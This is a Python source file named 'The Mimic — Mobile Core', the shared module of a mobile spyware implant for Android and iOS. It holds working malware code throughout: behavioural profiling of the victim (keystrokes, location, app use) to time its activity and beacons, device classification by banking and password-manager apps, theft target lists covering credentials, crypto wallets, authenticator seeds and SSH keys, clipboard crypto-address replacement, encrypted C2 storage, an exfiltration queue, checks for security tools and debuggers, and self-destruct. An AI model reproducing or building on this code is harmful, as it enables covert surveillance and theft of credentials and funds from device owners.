"""
The Mimic — Mobile Core
Shared behavioral envelope, machine classification, and session management
for Android and iOS implants. Platform-agnostic logic lives here.

All mobile modules import from this core.
"""
import os
import sys
import json
import time
import uuid
import hashlib
import base64
import struct
import threading
import tempfile
from datetime import datetime, timedelta
from collections import defaultdict
from pathlib import Path


# ============================================================
# SESSION IDENTITY
# ============================================================

class MimicSession:
    """Unique implant identity that persists across restarts."""

    def __init__(self, storage_backend=None):
        self.storage = storage_backend
        self.session_id = None
        self.install_time = None
        self.platform = None  # 'android', 'ios', 'windows'
        self.device_info = {}
        self._load_or_create()

    def _load_or_create(self):
        if self.storage:
            data = self.storage.get("mimic_session")
            if data:
                try:
                    d = json.loads(data)
                    self.session_id = d["session_id"]
                    self.install_time = d["install_time"]
                    self.platform = d["platform"]
                    self.device_info = d.get("device_info", {})
                    return
                except Exception:
                    pass
        self.session_id = str(uuid.uuid4())
        self.install_time = time.time()
        self._save()

    def _save(self):
        if self.storage:
            self.storage.put("mimic_session", json.dumps({
                "session_id": self.session_id,
                "install_time": self.install_time,
                "platform": self.platform,
                "device_info": self.device_info,
            }))

    def set_platform(self, platform):
        self.platform = platform
        self._save()

    def set_device_info(self, info):
        self.device_info.update(info)
        self._save()


# ============================================================
# BEHAVIORAL ENVELOPE — Platform-agnostic
# ============================================================

class BehavioralModel:
    """
    Statistical model of the user's normal behavior.
    Platform-specific profilers feed data into this model.
    All operational decisions are gated through is_within_envelope().
    """

    def __init__(self):
        self.active_hours = defaultdict(float)     # hour -> activity_score (0-1)
        self.app_usage = defaultdict(float)         # app_id -> usage_fraction
        self.network_baseline = defaultdict(list)   # hour -> [connection_counts]
        self.typing_rhythm = []                     # inter-key intervals in ms
        self.location_patterns = defaultdict(list)  # hour -> [(lat, lon)]
        self.idle_patterns = defaultdict(list)      # hour -> [idle_durations_ms]
        self.learn_start = None
        self.learn_hours = 48
        self.samples_collected = 0
        self._lock = threading.Lock()

    @property
    def model_ready(self):
        if self.learn_start is None:
            return False
        elapsed = (time.time() - self.learn_start) / 3600
        return elapsed >= self.learn_hours and self.samples_collected > 100

    def start_learning(self):
        self.learn_start = time.time()

    def record_activity(self, hour, app_id=None, connections=0,
                        idle_ms=0, lat=None, lon=None):
        with self._lock:
            self.active_hours[hour] = min(1.0, self.active_hours[hour] + 0.01)
            if app_id:
                self.app_usage[app_id] += 1
            if connections > 0:
                self.network_baseline[hour].append(connections)
            if idle_ms > 0:
                self.idle_patterns[hour].append(idle_ms)
            if lat is not None and lon is not None:
                self.location_patterns[hour].append((lat, lon))
            self.samples_collected += 1

    def record_keystroke_interval(self, interval_ms):
        with self._lock:
            self.typing_rhythm.append(interval_ms)
            if len(self.typing_rhythm) > 10000:
                self.typing_rhythm = self.typing_rhythm[-5000:]

    def is_within_envelope(self, current_hour=None, connections=None):
        """Gate function: should we operate right now?"""
        if current_hour is None:
            current_hour = datetime.now().hour

        # Check if this hour is normally active
        if self.active_hours.get(current_hour, 0) < 0.05:
            return False

        # Check network baseline if provided
        if connections is not None:
            baseline = self.network_baseline.get(current_hour, [])
            if baseline:
                avg = sum(baseline) / len(baseline)
                stddev = (sum((x - avg) ** 2 for x in baseline) / len(baseline)) ** 0.5
                if connections > avg + 2 * stddev:
                    return False

        return True

    def get_beacon_delay(self, base_delay=300):
        """Return shaped beacon interval based on learned traffic patterns."""
        hour = datetime.now().hour
        activity = self.active_hours.get(hour, 0.1)
        # More active hours = shorter delay (more traffic to hide in)
        # Less active hours = longer delay (don't stand out)
        factor = max(0.5, 2.0 - activity * 2)
        return int(base_delay * factor)

    def get_expected_location(self, hour=None):
        """Return centroid of expected location for this hour."""
        if hour is None:
            hour = datetime.now().hour
        locs = self.location_patterns.get(hour, [])
        if not locs:
            return None
        avg_lat = sum(l[0] for l in locs) / len(locs)
        avg_lon = sum(l[1] for l in locs) / len(locs)
        return (avg_lat, avg_lon)

    def serialize(self):
        with self._lock:
            return json.dumps({
                "active_hours": dict(self.active_hours),
                "app_usage": dict(self.app_usage),
                "network_baseline": {str(k): v for k, v in self.network_baseline.items()},
                "typing_rhythm": self.typing_rhythm[-500:],  # Keep last 500 for roundtrip
                "location_patterns": {str(k): v for k, v in self.location_patterns.items()},
                "idle_patterns": {str(k): v for k, v in self.idle_patterns.items()},
                "learn_start": self.learn_start,
                "learn_hours": self.learn_hours,
                "samples_collected": self.samples_collected,
            })

    @classmethod
    def deserialize(cls, data):
        model = cls()
        d = json.loads(data)
        model.active_hours = defaultdict(float, {int(k): v for k, v in d.get("active_hours", {}).items()})
        model.app_usage = defaultdict(float, d.get("app_usage", {}))
        model.network_baseline = defaultdict(list, {int(k): v for k, v in d.get("network_baseline", {}).items()})
        model.location_patterns = defaultdict(list, {int(k): [tuple(x) for x in v] for k, v in d.get("location_patterns", {}).items()})
        model.idle_patterns = defaultdict(list, {int(k): v for k, v in d.get("idle_patterns", {}).items()})
        model.typing_rhythm = d.get("typing_rhythm", [])
        model.learn_start = d.get("learn_start")
        model.learn_hours = d.get("learn_hours", 48)
        model.samples_collected = d.get("samples_collected", 0)
        return model


# ============================================================
# MOBILE TARGET CLASSIFICATION
# ============================================================

class MobileTargetClassifier:
    """Classify mobile device role: personal, work, BYOD, finance, developer."""

    class DeviceType:
        PERSONAL = "personal"
        WORK = "work"
        BYOD = "byod"
        FINANCE = "finance"
        DEVELOPER = "developer"
        HIGH_VALUE = "high_value"

    WORK_INDICATORS = {
        "apps": [
            "com.microsoft.teams", "com.microsoft.outlook",
            "com.slack", "com.cisco.webex", "com.zoom.videomeetings",
            "com.google.android.apps.work", "com.samsung.knox",
            "com.citrix.receiver", "com.vmware.view",
            "com.mobileiron", "com.airwatch.androidagent",
        ],
        "profiles": ["MDM", "Exchange", "VPN"],
    }

    FINANCE_INDICATORS = {
        "apps": [
            "com.chase.sig.android", "com.wf.wellsfargomobile",
            "com.bankofamerica.cashpromobile", "com.citi.citimobile",
            "com.paypal.android.p2pmobile", "com.venmo",
            "com.coinbase.android", "com.binance.dev",
            "com.kraken.trade", "com.robinhood.android",
            "com.squareup.cash", "com.sofi.mobile",
        ],
    }

    DEVELOPER_INDICATORS = {
        "apps": [
            "com.termux", "com.github.android",
            "com.jetbrains.rider", "com.x0.stardust",
            "com.arachnoid.sshelper", "org.connectbot",
            "com.sonelli.juicessh", "com.server.auditor",
        ],
        "files": [".ssh/", ".git/", ".kube/", ".aws/"],
    }

    HIGH_VALUE_INDICATORS = {
        "apps": [
            "com.google.android.apps.authenticator2",
            "org.keepassxc", "com.onepassword.android",
            "com.lastpass.lpandroid", "com.bitwarden.android",
            "com.yubico.yubioath", "com.authy.authy",
        ],
    }

    @classmethod
    def classify(cls, installed_apps, has_mdm=False, has_work_profile=False):
        scores = defaultdict(float)

        for app in installed_apps:
            app_lower = app.lower()
            if app_lower in cls.WORK_INDICATORS["apps"]:
                scores[cls.DeviceType.WORK] += 3
            if app_lower in cls.FINANCE_INDICATORS["apps"]:
                scores[cls.DeviceType.FINANCE] += 3
            if app_lower in cls.DEVELOPER_INDICATORS["apps"]:
                scores[cls.DeviceType.DEVELOPER] += 3
            if app_lower in cls.HIGH_VALUE_INDICATORS["apps"]:
                scores[cls.DeviceType.HIGH_VALUE] += 5

        if has_mdm:
            scores[cls.DeviceType.WORK] += 10
        if has_work_profile:
            scores[cls.DeviceType.BYOD] += 8
            scores[cls.DeviceType.WORK] += 3

        # Personal is the default / fallback
        scores[cls.DeviceType.PERSONAL] = 1

        best = max(scores, key=scores.get)
        total = sum(scores.values())
        confidence = scores[best] / total if total > 0 else 0

        return {
            "type": best,
            "confidence": confidence,
            "scores": dict(scores),
        }


# ============================================================
# MOBILE MISSION TEMPLATES
# ============================================================

class MobileMission:
    """Mission templates selected based on device classification."""

    MISSIONS = {
        "personal": {
            "priority_targets": [
                "browser_credentials", "crypto_wallets", "photo_library",
                "messaging_apps", "social_media_tokens", "contacts",
                "location_history", "wifi_passwords",
            ],
            "clipboard_monitor": True,
            "crypto_replace": True,
            "screen_capture_triggers": [
                "bank", "login", "password", "coinbase", "binance",
                "paypal", "venmo", "cashapp",
            ],
        },
        "work": {
            "priority_targets": [
                "browser_credentials", "email_tokens", "vpn_configs",
                "wifi_passwords", "contacts", "documents",
                "cloud_tokens", "ssh_keys", "messaging_apps",
            ],
            "clipboard_monitor": True,
            "crypto_replace": False,
            "screen_capture_triggers": [
                "login", "admin", "dashboard", "console",
                "vpn", "remote", "password",
            ],
        },
        "byod": {
            "priority_targets": [
                "browser_credentials", "email_tokens", "vpn_configs",
                "work_profile_data", "personal_credentials",
                "contacts", "messaging_apps",
            ],
            "clipboard_monitor": True,
            "crypto_replace": False,
            "screen_capture_triggers": [
                "login", "admin", "corporate", "vpn", "password",
            ],
        },
        "finance": {
            "priority_targets": [
                "browser_credentials", "banking_apps", "crypto_wallets",
                "investment_apps", "tax_documents", "financial_statements",
                "payment_tokens",
            ],
            "clipboard_monitor": True,
            "crypto_replace": True,
            "screen_capture_triggers": [
                "bank", "trade", "transfer", "balance", "account",
                "portfolio", "coinbase", "binance", "robinhood",
            ],
        },
        "developer": {
            "priority_targets": [
                "ssh_keys", "cloud_tokens", "api_keys", "git_credentials",
                "browser_credentials", "env_files", "kubeconfig",
                "docker_credentials",
            ],
            "clipboard_monitor": True,
            "crypto_replace": False,
            "screen_capture_triggers": [
                "login", "admin", "console", "dashboard", "aws",
                "azure", "gcp", "password",
            ],
        },
        "high_value": {
            "priority_targets": [
                "password_manager_db", "authenticator_seeds",
                "browser_credentials", "crypto_wallets",
                "ssh_keys", "cloud_tokens", "all_credentials",
            ],
            "clipboard_monitor": True,
            "crypto_replace": True,
            "screen_capture_triggers": [
                "login", "password", "seed", "recovery", "backup",
                "key", "vault", "authenticator",
            ],
        },
    }

    @classmethod
    def get_mission(cls, device_type):
        return cls.MISSIONS.get(device_type, cls.MISSIONS["personal"])


# ============================================================
# CRYPTO UTILITIES — Shared encryption for all platforms
# ============================================================

class MimicCrypto:
    """Lightweight encryption for stored data and C2 comms."""

    @staticmethod
    def derive_key(seed, salt=b"mimic_2026"):
        """PBKDF2-like key derivation using hashlib."""
        key = seed.encode() if isinstance(seed, str) else seed
        for _ in range(10000):
            key = hashlib.sha256(salt + key).digest()
        return key

    @staticmethod
    def xor_crypt(data, key):
        """XOR encryption — fast, no dependencies."""
        if isinstance(data, str):
            data = data.encode()
        if isinstance(key, str):
            key = key.encode()
        key_len = len(key)
        return bytes(data[i] ^ key[i % key_len] for i in range(len(data)))

    @staticmethod
    def rc4(data, key):
        """RC4 stream cipher — stronger than XOR, still no dependencies."""
        if isinstance(key, str):
            key = key.encode()
        S = list(range(256))
        j = 0
        for i in range(256):
            j = (j + S[i] + key[i % len(key)]) & 0xFF
            S[i], S[j] = S[j], S[i]
        i = j = 0
        out = bytearray(len(data))
        for k in range(len(data)):
            i = (i + 1) & 0xFF
            j = (j + S[i]) & 0xFF
            S[i], S[j] = S[j], S[i]
            out[k] = data[k] ^ S[(S[i] + S[j]) & 0xFF]
        return bytes(out)

    @staticmethod
    def machine_key():
        """Generate a machine-bound encryption key."""
        components = []
        # Use platform-available identifiers
        try:
            import platform
            components.append(platform.node())
            components.append(platform.machine())
            components.append(platform.processor())
        except Exception:
            pass
        seed = "|".join(components) or "mimic_default"
        return MimicCrypto.derive_key(seed)


# ============================================================
# PORTABLE STORAGE BACKEND
# ============================================================

class FileStorage:
    """Simple file-based storage for platforms without ADS."""

    def __init__(self, base_dir=None):
        if base_dir is None:
            base_dir = os.path.join(tempfile.gettempdir(), ".cache", "sync")
        self.base_dir = base_dir
        os.makedirs(self.base_dir, exist_ok=True)
        self._key = MimicCrypto.machine_key()

    def _path(self, name):
        h = hashlib.md5(name.encode()).hexdigest()
        return os.path.join(self.base_dir, h)

    def put(self, name, data):
        if isinstance(data, str):
            data = data.encode()
        encrypted = MimicCrypto.rc4(data, self._key)
        with open(self._path(name), "wb") as f:
            f.write(encrypted)

    def get(self, name):
        path = self._path(name)
        if not os.path.exists(path):
            return None
        with open(path, "rb") as f:
            encrypted = f.read()
        return MimicCrypto.rc4(encrypted, self._key).decode(errors="replace")

    def delete(self, name):
        path = self._path(name)
        if os.path.exists(path):
            os.remove(path)

    def list_keys(self):
        return os.listdir(self.base_dir)

    def wipe(self):
        import shutil
        if os.path.exists(self.base_dir):
            shutil.rmtree(self.base_dir, ignore_errors=True)


# ============================================================
# EXFIL QUEUE — Platform-agnostic priority queue
# ============================================================

class ExfilQueue:
    """Priority queue for data exfiltration across all platforms."""

    def __init__(self, max_size_bytes=50 * 1024 * 1024):
        self._queue = []  # (priority, timestamp, data_type, data)
        self._lock = threading.Lock()
        self._total_bytes = 0
        self.max_size = max_size_bytes

    def enqueue(self, data, data_type="generic", priority=5):
        """Add data to exfil queue. Lower priority number = higher urgency."""
        if isinstance(data, str):
            data = data.encode()
        with self._lock:
            if self._total_bytes + len(data) > self.max_size:
                # Drop lowest priority items to make room
                self._queue.sort(key=lambda x: x[0])
                while self._queue and self._total_bytes + len(data) > self.max_size:
                    _, _, _, dropped = self._queue.pop()
                    self._total_bytes -= len(dropped)
            self._queue.append((priority, time.time(), data_type, data))
            self._total_bytes += len(data)

    def dequeue(self, max_bytes=65536):
        """Get next batch of data for exfiltration."""
        with self._lock:
            if not self._queue:
                return None
            # Sort by priority (ascending) then timestamp (ascending)
            self._queue.sort(key=lambda x: (x[0], x[1]))
            batch = []
            batch_size = 0
            remaining = []
            for item in self._queue:
                if batch_size + len(item[3]) <= max_bytes:
                    batch.append(item)
                    batch_size += len(item[3])
                else:
                    remaining.append(item)
            self._queue = remaining
            self._total_bytes -= batch_size
            return batch if batch else None

    @property
    def pending_count(self):
        return len(self._queue)

    @property
    def pending_bytes(self):
        return self._total_bytes


# ============================================================
# ANTI-ANALYSIS — Mobile-aware
# ============================================================

class MobileAntiAnalysis:
    """Detect analysis/forensic tools on mobile platforms."""

    ANDROID_FORENSIC_APPS = [
        "com.lookout", "com.lookout.enterprise",
        "com.zimperium.zips", "com.zimperium.mtd",
        "com.crowdstrike.mobile", "com.crowdstrike.falcon",
        "org.iverify.iverify",
        "com.microsoft.scmx",  # Defender for Endpoint
        "com.bitdefender.security",
        "com.kaspersky.security.android",
        "com.avast.android.mobilesecurity",
        "com.symantec.mobilesecurity",
        "eu.thedarknets.rooChecker", "com.scottyab.rootbeer",
        "com.devadvance.rootcloak",
        "com.topjohnwu.magisk",
        "com.nianticlabs.pokemongo",  # SafetyNet/Integrity checker
    ]

    ANDROID_FORENSIC_BINARIES = [
        "frida-server", "frida-agent", "frida-gadget",
        "gdb", "lldb", "strace", "ltrace",
        "tcpdump", "busybox",
        "su", "magisk", "magiskhide",
    ]

    IOS_FORENSIC_APPS = [
        "com.trailofbits.iverify",
        "com.lookout.lookout",
        "com.zimperium.zips",
    ]

    @classmethod
    def check_android(cls, installed_apps=None, check_binaries=True):
        """Returns set of detected forensic indicators."""
        threats = set()

        if installed_apps:
            for app in installed_apps:
                if app in cls.ANDROID_FORENSIC_APPS:
                    threats.add(f"app:{app}")

        if check_binaries:
            for binary in cls.ANDROID_FORENSIC_BINARIES:
                for path_prefix in ["/system/bin/", "/system/xbin/",
                                    "/data/local/tmp/", "/sbin/"]:
                    if os.path.exists(path_prefix + binary):
                        threats.add(f"binary:{binary}")

        # Check for debugger
        try:
            with open("/proc/self/status", "r") as f:
                for line in f:
                    if line.startswith("TracerPid:"):
                        pid = int(line.split(":")[1].strip())
                        if pid != 0:
                            threats.add("debugger_attached")
        except Exception:
            pass

        # Check for emulator
        emulator_props = [
            ("ro.hardware", ["goldfish", "ranchu", "vbox"]),
            ("ro.product.model", ["sdk", "emulator", "Android SDK"]),
            ("ro.kernel.qemu", ["1"]),
        ]
        for prop, indicators in emulator_props:
            try:
                import subprocess
                result = subprocess.run(
                    ["getprop", prop], capture_output=True, text=True, timeout=3
                )
                val = result.stdout.strip().lower()
                if any(ind.lower() in val for ind in indicators):
                    threats.add(f"emulator:{prop}")
            except Exception:
                pass

        return threats

    @classmethod
    def check_ios(cls):
        """Returns set of detected forensic indicators on iOS."""
        threats = set()

        # Check for jailbreak indicators (which means forensic tools may be present)
        jb_paths = [
            "/Applications/Cydia.app",
            "/Applications/Sileo.app",
            "/usr/sbin/sshd",
            "/usr/bin/ssh",
            "/private/var/lib/apt/",
            "/private/var/stash",
            "/usr/libexec/cydia/",
            "/var/jb/",
        ]
        for p in jb_paths:
            if os.path.exists(p):
                threats.add(f"jailbreak:{p}")

        # Check for Lockdown Mode (reduces attack surface dramatically)
        # Lockdown Mode disables JIT, restricts iMessage, blocks MDM
        try:
            import subprocess
            result = subprocess.run(
                ["defaults", "read", "com.apple.security.lockdownmode", "LDMGlobalEnabled"],
                capture_output=True, text=True, timeout=3
            )
            if result.stdout.strip() == "1":
                threats.add("lockdown_mode_enabled")
        except Exception:
            pass

        return threats


# ============================================================
# LIFECYCLE MANAGER — Mobile
# ============================================================

class MobileLifecycle:
    """
    Mobile implant lifecycle management.
    Phases: LEARN -> ACTIVE -> DORMANT -> DESTRUCT
    """

    PHASE_LEARN = "learning"
    PHASE_ACTIVE = "active"
    PHASE_DORMANT = "dormant"
    PHASE_DESTRUCT = "destruct"

    def __init__(self, storage=None):
        self.storage = storage or FileStorage()
        self.model = BehavioralModel()
        self.session = MimicSession(self.storage)
        self.exfil = ExfilQueue()
        self.phase = self.PHASE_LEARN
        self._running = False
        self._threads = []

    def set_phase(self, phase):
        self.phase = phase
        self.storage.put("mimic_phase", phase)

    def get_phase(self):
        stored = self.storage.get("mimic_phase")
        if stored:
            self.phase = stored
        return self.phase

    def should_operate(self):
        """Master gate: should we do anything right now?"""
        if self.phase != self.PHASE_ACTIVE:
            return False
        return self.model.is_within_envelope()

    def destruct(self):
        """Clean removal of all artifacts."""
        self._running = False
        self.set_phase(self.PHASE_DESTRUCT)
        self.storage.wipe()


# tempfile imported at top of file
